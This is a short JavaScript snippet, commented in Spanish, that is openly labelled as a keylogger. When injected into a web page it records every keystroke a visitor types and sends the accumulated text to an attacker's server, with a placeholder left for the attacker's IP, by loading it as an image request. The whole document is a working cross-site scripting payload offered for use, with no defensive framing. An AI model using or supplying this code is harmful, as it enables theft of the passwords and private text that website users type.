//Keylogger que te envia el codigo de teclado al servidor//
<script>
    
    var k = "";
    document.onkeypress = function(e){
        e = e || window.event;
        k += e.key;
        var i = new Image();
        i.src = "http://Tu_IP/" + k;
    }
</script>
